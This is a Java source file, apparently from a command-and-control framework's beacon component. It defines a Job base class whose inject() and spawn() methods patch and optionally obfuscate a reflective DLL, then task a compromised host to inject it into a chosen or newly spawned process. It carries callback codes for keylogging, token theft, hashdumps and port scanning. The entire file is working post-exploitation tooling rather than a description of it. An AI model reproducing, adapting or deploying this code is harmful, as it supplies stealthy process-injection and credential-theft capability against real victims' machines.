package beacon;

import common.CommonUtils;
import common.ReflectiveDLL;
import common.SleevedResource;
import pe.PostExObfuscator;
import sleep.runtime.SleepUtils;

import java.util.Stack;

public abstract class Job {
    public static final int CALLBACK_OUTPUT = 0;
    public static final int CALLBACK_KEYSTROKES = 1;
    public static final int CALLBACK_FILE = 2;
    public static final int CALLBACK_SCREENSHOT = 3;
    public static final int CALLBACK_CLOSE = 4;
    public static final int CALLBACK_READ = 5;
    public static final int CALLBACK_CONNECT = 6;
    public static final int CALLBACK_PING = 7;
    public static final int CALLBACK_FILE_WRITE = 8;
    public static final int CALLBACK_FILE_CLOSE = 9;
    public static final int CALLBACK_PIPE_OPEN = 10;
    public static final int CALLBACK_PIPE_CLOSE = 11;
    public static final int CALLBACK_PIPE_READ = 12;
    public static final int CALLBACK_POST_ERROR = 13;
    public static final int CALLBACK_PIPE_PING = 14;
    public static final int CALLBACK_TOKEN_STOLEN = 15;
    public static final int CALLBACK_TOKEN_GETUID = 16;
    public static final int CALLBACK_PROCESS_LIST = 17;
    public static final int CALLBACK_POST_REPLAY_ERROR = 18;
    public static final int CALLBACK_PWD = 19;
    public static final int CALLBACK_JOBS = 20;
    public static final int CALLBACK_HASHDUMP = 21;
    public static final int CALLBACK_PENDING = 22;
    public static final int CALLBACK_ACCEPT = 23;
    public static final int CALLBACK_NETVIEW = 24;
    public static final int CALLBACK_PORTSCAN = 25;
    public static final int CALLBACK_DEAD = 26;
    public static final int CALLBACK_SSH_STATUS = 27;
    public static final int CALLBACK_CHUNK_ALLOCATE = 28;
    public static final int CALLBACK_CHUNK_SEND = 29;
    public static final int CALLBACK_OUTPUT_OEM = 30;
    public static final int CALLBACK_ERROR = 31;
    public static final int CALLBACK_OUTPUT_UTF8 = 32;
    protected CommandBuilder builder = new CommandBuilder();
    protected TaskBeacon tasker;
    protected String arch = "";
    protected int pid = 0;

    public Job(TaskBeacon taskBeacon) {
        this.tasker = taskBeacon;
    }

    public boolean isInject() {
        return this.pid != 0;
    }

    public int getJobType() {
        return 40;
    }

    public abstract String getDescription();

    public abstract String getShortDescription();

    public abstract String getDLLName();

    public abstract String getPipeName();

    public abstract int getCallbackType();

    public abstract int getWaitTime();

    public boolean ignoreToken() {
        return true;
    }

    public String getTactic() {
        return "";
    }

    public String getTactics(String id) {
        return "".equals(this.getTactic()) ? id : this.getTactic() + ", " + id;
    }

    public void obfuscate(PostExObfuscator postExObfuscator, byte[] var2) {
    }

    public byte[] _obfuscate(byte[] bytes) {
        PostExObfuscator postExObfuscator = new PostExObfuscator();
        postExObfuscator.process(bytes);
        this.obfuscate(postExObfuscator, bytes);
        return postExObfuscator.getImage();
    }

    public byte[] fix(byte[] var1) {
        return var1;
    }

    public byte[] setupSmartInject(byte[] var1) {
        return !this.tasker.useSmartInject() ? var1 : PostExObfuscator.setupSmartInject(var1);
    }

    public byte[] getDLLContent() {
        return SleevedResource.readResource(this.getDLLName());
    }

    public void inject(String bid, int pid, String arch) {
        this.pid = pid;
        this.arch = arch;
        byte[] dllContent = this.getDLLContent();
        if (arch.equals("x64")) {
            dllContent = ReflectiveDLL.patchDOSHeaderX64(dllContent, ReflectiveDLL.EXIT_FUNK_THREAD);
            this.builder.setCommand(43);
        } else {
            dllContent = ReflectiveDLL.patchDOSHeader(dllContent, ReflectiveDLL.EXIT_FUNK_THREAD);
            this.builder.setCommand(9);
        }

        String pipeName = "\\\\.\\pipe\\" + this.tasker.getPostExPipeName(this.getPipeName());

        dllContent = CommonUtils.patch(dllContent, "\\\\.\\pipe\\" + this.getPipeName(), pipeName);
        dllContent = this.fix(dllContent);
        dllContent = this.tasker.getThreadFix().apply(dllContent);
        if (this.tasker.obfuscatePostEx()) {
            dllContent = this._obfuscate(dllContent);
        }

        dllContent = this.setupSmartInject(dllContent);

        byte[] rawPayload = null;
        String hasUserDefined = this.tasker.checkProcessInjectExplicitHook(bid, dllContent, pid, 0, arch);
        if (CommonUtils.isNullOrEmpty(hasUserDefined)) {
            this.builder.addInteger(pid);
            this.builder.addInteger(0);
            this.builder.addString(CommonUtils.bString(dllContent));
            rawPayload = this.builder.build();
        }

        // get output under user defined payload
        this.builder.setCommand(this.getJobType());
        this.builder.addInteger(pid);
        this.builder.addShort(this.getCallbackType());
        this.builder.addShort(this.getWaitTime());
        this.builder.addLengthAndString(pipeName);
        this.builder.addLengthAndString(this.getShortDescription());
        byte[] userDefinedPayload = this.builder.build();

        if (rawPayload != null) {
            this.tasker.task(bid, rawPayload, userDefinedPayload, this.getDescription(), this.getTactics("T1055"));
        } else {
            this.tasker.task(bid, userDefinedPayload, this.getDescription(), this.getTactics("T1055"));
        }
    }

    public void spawn(String bid, String arch) {
        this.arch = arch;
        byte[] dllContent = this.getDLLContent();
        if (arch.equals("x64")) {
            dllContent = ReflectiveDLL.patchDOSHeaderX64(dllContent, 1453503984);
            if (this.ignoreToken()) {
                this.builder.setCommand(44);
            } else {
                this.builder.setCommand(90);
            }
        } else {
            dllContent = ReflectiveDLL.patchDOSHeader(dllContent, 1453503984);
            if (this.ignoreToken()) {
                this.builder.setCommand(1);
            } else {
                this.builder.setCommand(89);
            }
        }

        String pipeName = "\\\\.\\pipe\\" + this.tasker.getPostExPipeName(this.getPipeName());
        dllContent = CommonUtils.patch(dllContent, "\\\\.\\pipe\\" + this.getPipeName(), pipeName);
        dllContent = this.fix(dllContent);
        dllContent = this.tasker.getThreadFix().apply(dllContent);
        if (this.tasker.obfuscatePostEx()) {
            dllContent = this._obfuscate(dllContent);
        }

        dllContent = this.setupSmartInject(dllContent);

        Stack stack = new Stack();
        stack.push(SleepUtils.getScalar(arch));
        stack.push(SleepUtils.getScalar(this.ignoreToken()));
        stack.push(SleepUtils.getScalar(dllContent));
        stack.push(SleepUtils.getScalar(bid));

        String hasUserDefined = this.tasker.getClient().getScriptEngine().format("PROCESS_INJECT_SPAWN", stack);
        byte[] rawPayload = null;
        if (CommonUtils.isNullOrEmpty(hasUserDefined)) {
            this.builder.addString(CommonUtils.bString(dllContent));
            rawPayload = this.builder.build();
        }

        // get output under user defined payload
        this.builder.setCommand(this.getJobType());
        this.builder.addInteger(0);
        this.builder.addShort(this.getCallbackType());
        this.builder.addShort(this.getWaitTime());
        this.builder.addLengthAndString(pipeName);
        this.builder.addLengthAndString(this.getShortDescription());
        byte[] userDefinedPayload = this.builder.build();

        if (rawPayload != null) {
            this.tasker.task(bid, rawPayload, userDefinedPayload, this.getDescription(), this.getTactics("T1093"));
        } else {
            this.tasker.task(bid, userDefinedPayload, this.getDescription(), this.getTactics("T1093"));
        }
    }
}
